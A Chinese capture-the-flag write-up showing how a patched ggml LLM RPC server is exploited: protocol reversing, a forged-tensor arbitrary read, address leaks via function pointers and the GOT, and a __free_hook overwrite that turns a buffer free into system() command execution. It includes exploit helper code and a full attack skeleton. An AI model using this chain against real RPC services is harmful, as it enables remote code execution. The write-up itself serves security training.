# 自研协议服务端 pwn —— LLM 框架 RPC 的任意读写

> 来源实战：`ext.pwn.llama-hack`（强网杯）。目标是一个基于 ggml 的 RPC server，改了一个 `diff.patch` 引入漏洞。
> 通用价值：**没有标准 malloc 堆题、没有常见菜单**的题目，如何从"自研协议 + 结构体伪造"打到 RCE。

---

## 1. 这类题的特征

| 特征 | 表现 | 应对 |
|---|---|---|
| 协议自研 | 自定义 `cmd` 编号 + 长度帧，没有 libpwn 现成模板 | 先逆 `read_cmd`/`handle`，画出 cmd 表 |
| 对象自管理 | 不直接用 `malloc`，自己在 chunk 里就地构造结构体 | 追构造函数，确认字段布局与偏移 |
| 漏洞是补丁引入 | 附件带 `diff.patch` | 直接看 patch，比逆整个二进制快 10 倍 |
| 无菜单交互 | 服务端跑在 socket 上，fd 往往是 3/4/5 | 脚本里对 fd 做遍历尝试 |

**第一步永远是读 `diff.patch`。** 本题 patch 只加了 `EDIT_BUFFER`（cmd=11），实现是裸 `memcpy`：

```cpp
bool rpc_server::edit_buffer(const std::vector<uint8_t> & input) {
    uint64_t edit_buf;  memcpy(&edit_buf,  input.data(),   8);
    uint64_t edit_size; memcpy(&edit_size, input.data() + 8, 8);
    if (input.size() < 16 + edit_size) return false;
    memcpy((char*)edit_buf, input.data() + 16, edit_size);   // 任意地址写
}
```

配套改动：`alloc_buffer` 限制 `size >= 0x200`（不让你一次要太大），`set_tensor` 被禁用（堵掉正常的 tensor 写原语）。
——作者的意图很清楚：**拿走你原本的写原语，再塞一个更粗暴的**。

## 2. 协议逆向

帧格式：

```
[1 byte cmd][8 byte u64 len][payload...]
```

响应：

```
[8 byte u64 len][data...]
```

handler 返回 `false` 立即断连，所以**任何一步格式错都会表现为"服务没反应/被踢"**，不是崩。排错时优先怀疑帧格式。

本题相关的 cmd：

| cmd | 名称 | payload | 作用 |
|---|---|---|---|
| 0 | HELLO | — | 握手 |
| 5 | ALLOC_BUFFER | `[u64 size]` | 返回 `[handle][?]` |
| 6 | BUFFER_GET_BASE | `[u64 handle]` | 返回数据区地址 |
| 7 | GET_TENSOR | `[rpc_tensor]` | 读 tensor 数据 |
| 9 | FREE_BUFFER | `[u64 handle]` | 释放 |
| 11 | EDIT_BUFFER | `[u64 addr][u64 size][data]` | **任意写** |

## 3. 任意读：伪造 `rpc_tensor`

`get_tensor` 走 `deserialize_tensor` 建 tensor：

```cpp
tensor->data   = rpc_tensor->data;      // 直接采用攻击者的指针
tensor->buffer = 查表(rpc_tensor->buffer) // 只校验 buffer 属于已分配集合
```

于是：**buffer 字段填一个合法 handle，data 字段填目标地址**，`ggml_backend_tensor_get` 就会把目标地址的内容回写出来。

唯一障碍是 `ggml_nbytes()` 的断言：

```c
GGML_ASSERT(ggml_nelements(tensor) * ggml_element_size(tensor) == nb)
```

所以要伪造自洽的 `ne` / `nb`。最省事的做法：`ne[0] = n, nb[0] = 1`，其余维度置 1/0，让乘积恰好等于 `nb`。

```python
def fake_tensor(buffer_handle, addr, n):
    t = bytearray(0x60)
    put_qword(t, 0x00, addr)          # data ← 任意地址
    put_qword(t, 0x08, buffer_handle) # buffer 合法 handle
    put_u32(t, 0x20, 1)               # type = F32
    put_qword(t, 0x28, n)             # ne[0]
    put_qword(t, 0x30, 1)             # nb[0]
    return bytes(t)
```

## 4. 泄漏链

### 4.1 堆地址

`ALLOC_BUFFER` 返回两个 qword：

```
[0] = handle（结构体指针）
[1] = 0x120   ← 不是数据地址！
```

最初把它当数据地址去写，会把服务写崩。正确做法是再发一次 `BUFFER_GET_BASE(handle)`。这个坑值得记住：**自研实现里"返回缓冲区地址"经常省略，要单独请求**。

### 4.2 libggml 基址

buffer 结构体是用 `ggml_backend_buffer_init` 就地初始化的，9 个函数指针作为**值**存在结构体里：

```
offset 0x00: iface[0] = ggml_backend_cpu_buffer_name   (0x95590, 在 .text)
offset 0x08: iface[1] = ...
...
```

所以 `read(handle + 0)` 拿到的第一个 qword 就是一个**指向 libggml 的函数指针**，减去静态偏移即得基址。校验方式：读 `base` 处 4 字节应是 `\x7fELF`。

> 判别技巧：偏移落在 `.text` 不是错误信号，反而是"函数地址被当作值存储"的正常现象。凡是 `xxx_init` 把函数表塞进结构体的实现，都适合做泄漏源。

### 4.3 libc 基址

`read(base + GOT.free 的偏移)` → 拿到 libc 中 `free` 的真实地址 → 减符号偏移。

```python
libggml_base = leak_name - 0x95590          # 先用 ELF 头校验
got_free     = read(libggml_base + 0x128950)  # .rela.plt 的 r_offset
libc_base    = got_free - 0x9a6d0
```

## 5. 从任意写到 RCE

本题 glibc 2.31，`__free_hook` 还在，路径最短：

```cpp
// ggml_backend_cpu_buffer_free_buffer 反汇编结果
mov rdi, [rdi + 0x50]    // context 字段
jmp free
```

`+0x50` 的 `context` 是普通字段，可被任意写覆盖，于是 `free()` 的参数**完全可控**：

1. 把命令串写进已分配的堆缓冲区
2. `write(handle + 0x50, 命令串地址)` —— 让 `context` 指向命令
3. `write(__free_hook, system)`
4. `FREE_BUFFER(handle)` → `free(context)` → `system("cat /flag*")`

**关键洞察**：不需要劫持 vtable，也不需要控制 buffer 里的函数指针；只要有一个"以结构体字段为参数调用 libc 函数"的调用点，配合任意写就是 RCE。

## 6. 两个必须踩过的坑

### 6.1 命令输出先于 RPC 响应头

`system()` 把输出直接写进 socket fd，而服务端之后才发 8 字节长度头。所以触发后：

- **不要**按 `[8 字节长度][数据]` 解析响应
- 直接裸读 socket 到超时，就能看到命令回显

### 6.2 fd 不固定

listen fd = 3、accept fd = 4 是常见布局，但不同实现会变。脚本里遍历 `4,5,3,6` 最稳。

## 7. 完整利用骨架

```python
alloc(0x1f0)                      # 拿 handle
base = get_base(handle)           # 单独请求，别用 alloc 的第二个 qword
leak = read(handle + 0)           # iface[0] → libggml
assert read(libggml + 0)[:4] == b'\x7fELF'
got  = read(libggml + 0x128950)   # GOT.free → libc
edit(base, cmd_string)            # 任意写：命令串进堆
edit(handle + 0x50, base)         # context = 命令串
edit(__free_hook, system)         # hook
free_buffer(handle)               # 触发
raw = read_all(sock)              # 裸读，别解帧头
```

## 8. 同类题的自检清单

遇到"自研服务端 + 结构体自管理"的 pwn：

- [ ] `diff.patch` 是否直接暴露了新增 cmd？
- [ ] cmd 表是否完整逆完（尤其被禁用的原语附近往往有替代品）？
- [ ] 结构体是否就地构造（`malloc(size+0x20)` 这类）？字段偏移是否确认？
- [ ] 是否有"指针字段被当作参数传给 libc 函数"的调用点（free/read/write/memcpy wrapper）？
- [ ] 返回值里哪些是句柄、哪些是地址？地址需要不需要单独请求？
- [ ] 断言/长度校验用哪几个字段？能否用自洽值绕过？
- [ ] 目标 glibc 版本：hook 还在不在？不在就转 FSOP / `__call_tls_dtors` / setcontext。
- [ ] 触发后输出走 socket 还是走 RPC 帧？会不会打乱解析？

## 9. 与标准堆题的差异

| | 标准 malloc 题 | 本题型 |
|---|---|---|
| 原语来源 | UAF / off-by-one / 溢出改 chunk 元数据 | 补丁里的裸 `memcpy` 任意写 + 伪造结构体任意读 |
| 泄漏源 | unsorted bin fd/bk、tcache 计数 | 结构体内存的函数指针（iface 表）、GOT |
| 控制流劫持 | 覆写 hook 或 vtable | 覆写"被当作参数解引用的字段"，让 libc 函数自己调用目标 |
| 主要难点 | 堆布局、safe-linking | 协议逆向、字段偏移、断言绕过 |

这类题的意义在于：**当堆利用模板失效时，攻击面转移到"数据结构本身"**——理解程序如何管理对象，比背 House of 系列更有用。
